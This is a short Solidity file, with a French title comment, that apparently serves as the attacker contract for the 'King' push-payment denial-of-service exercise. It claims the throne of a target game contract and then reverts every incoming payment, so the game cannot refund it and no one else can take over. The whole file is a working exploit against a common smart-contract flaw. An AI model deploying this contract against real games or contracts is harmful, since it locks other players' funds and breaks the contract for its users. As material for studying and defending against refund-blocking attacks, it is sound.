// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface IKing {
    function claimThrone() external payable;
}

/// @title GriefingKing — devient roi puis refuse tout remboursement
contract GriefingKing {
    function becomeKing(address game) external payable {
        IKing(game).claimThrone{value: msg.value}();
    }

    receive() external payable {
        revert("no refunds, I am king forever");
    }
}
